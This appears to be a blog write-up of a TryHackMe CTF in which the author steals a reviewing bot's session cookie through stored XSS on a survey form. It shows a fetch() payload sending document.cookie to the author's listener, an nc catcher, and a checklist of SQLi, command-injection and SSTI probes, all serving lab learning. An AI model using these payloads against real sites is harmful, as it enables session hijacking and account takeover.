---
no: 12
title: "Cupid's Matchmaker: Stealing a Cookie with Stored XSS"
summary: "A CTF on a matchmaking site where I stole the reviewing admin's cookie with stored XSS. Notes on the routine I run when I hit a form, and the reflected-vs-stored XSS difference."
section: ctf
tags: [ctf, tryhackme, xss, stored xss, cookie]
---

This time I solved a CTF called Cupid's Matchmaker, a matchmaking site. To get the flag you had to steal the reviewing admin's cookie with stored XSS. Here's how I did it, plus what I picked up along the way.

## Recon

First thing, I fuzzed for directories:

```bash
ffuf -u http://10.112.180.178:5000/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

That gave me `admin`, `login`, `logout` and `survey`.

![ffuf directory scan finding the admin, login, logout and survey paths](/images/012/ffuf-recon.png)

`admin` just threw "access denied" and sent me back to login. So to get into the admin panel I needed the admin's session, and that's where the whole cookie-stealing idea started.

## What I do first when I see a form

The real target was the `survey` form. I've got a routine for this now: fill the form in normally, send it, and watch the request, the response and the cookies first. Only then do I start poking at the inputs for web vulns.

## Reflected or stored?

I went with XSS first. It helps to keep the two kinds straight:

- **Reflected XSS:** what I type bounces straight back to me and runs client-side. The classic `alert`.
- **Stored XSS:** what I type gets saved on the server and runs in someone else's browser when they open the page.

The form said the team would go through every answer one by one. So someone was going to read what I typed, which is pretty much the ideal setup for stored XSS.

## Stealing the cookie with stored XSS

In the `name` field I put a script that ships the victim's cookie off to my IP:

```html
<script>fetch('http://10.112.68.31:8000/?c='+document.cookie)</script>
```

![the cookie-stealing script typed into the survey form's name field](/images/012/stored-xss-payload.png)

Once the admin reviewing the form (or the bot playing the admin) runs that script in their browser, their cookie lands wherever I'm listening.

To catch it, I opened a listener on my own box with netcat:

```bash
nc -lvnp 8000
```

A little after I sent the form, the connection came in and the cookie dropped right into my lap, flag and all:

![the request landing on the netcat listener, with the flag inside the cookie value](/images/012/cookie-capture.png)

(The `HeadlessChrome` user-agent gives it away that a bot opened the form. In these challenges the "victim" is usually a headless browser.)

## What I found out afterwards

The challenge was done, but a few things were still nagging me, so I went and asked. Writing them down here too, because this is the part I actually care about.

### What can I do with the cookie I stole?

What I stole is really a session cookie. When I log into a site it hands me a session cookie, I send it automatically on every request after that, and the server goes "ah, this is user X." So once I grab the admin's cookie, I've basically taken over their session. That's exactly why you can impersonate someone with it. In practice I drop the cookie into my own request (or paste it into the browser) and act as the admin.

### HttpOnly: why it sometimes just doesn't work

I never even checked HttpOnly during this challenge, I learned about it afterwards. HttpOnly is a flag on the cookie. It tells the browser: "keep sending this cookie with requests, but don't let JavaScript see it." So the cookie still works normally, it goes out on every request, but when you read `document.cookie` it's not in the list.

What that means for me: if the cookie had been HttpOnly, my `<script>fetch('.../?c='+document.cookie)</script>` payload would've come back empty and I'd have stolen nothing. It wasn't empty here, so there was no HttpOnly. Which means I tested for it without realizing: if the payload fires, HttpOnly isn't there.

And if I wanted to check up front, where would I look? Not at the request I submit the form with, but at the response that hands me the cookie. That's where the `Set-Cookie` line is, and HttpOnly next to it means it's protected:

```
Set-Cookie: session=a1b2c3; HttpOnly; Secure; SameSite=Lax
```

The quickest way is DevTools though: F12 > Application > Cookies, pick the site, and check the HttpOnly column for a tick.

### What exactly are cookies, headers and hidden fields?

Might as well pin these down, since they're all things to look at around a form:

- **Header:** the `key: value` lines in requests and responses. They carry metadata (`Content-Type`, `User-Agent`). Even a cookie travels inside a header: `Cookie: session=...`.
- **Cookie:** a little piece of data the browser stores. Most often it's a session, like I described above. Stealing it is what lets you step into someone else's shoes.
- **Hidden fields:** the `<input type="hidden">` elements in a form. The user doesn't see them, but they get submitted along with everything else. They usually hold a CSRF token, a user ID, a price, some state. The interesting bit is you can change them. Turn `user_id=5` into `1` and do I land on someone else's data (IDOR)? Turn `price=100` into `1`? You can see them in the page source (Ctrl+U) or in DevTools.

### What should come to mind when I see a form

I put together a little checklist for myself. For every input I ask "what can I feed this?":

| Vuln | What I try | Tell |
|---|---|---|
| **XSS** | `<script>`, `"><img src=x onerror=...>` | Does my input get printed as HTML somewhere? |
| **SQL Injection** | `'`, `' OR 1=1--` | Does the input hit a DB query, does the error change? |
| **CSRF** | Is there a token? | No anti-CSRF token in a hidden field/header |
| **IDOR** | Change the ID in a hidden field | things like `user_id`, `order_id` |
| **Price/role tampering** | Change `price`, `role`, `qty` | business-logic flaw |
| **Command Injection** | `; ls`, `\| whoami` | input goes into a system command |
| **SSTI** | `{{7*7}}` returning 49 | a template engine is processing it |
| **File Upload** | extension/shell tricks on a file field | `.php` instead of an image |
| **Open Redirect** | `?next=`, `?url=` fields | can you send it to another site |

And the practical reflex: drop a `'` and a `<b>test</b>` into every input and watch the response. If the quote breaks something, look at SQLi. If `<b>test</b>` comes back as bold, there's XSS. Those two tiny tests crack most doors open.

> **Lesson learned**
> Stored XSS boils down to this: if someone with more access than me reads what I type, I can make things happen as them. The second a form says "our team will review this" or "your comment will be posted", stored XSS should be the first thing on my mind. And looking at the request, response and cookies before I touch the form needs to be a reflex.
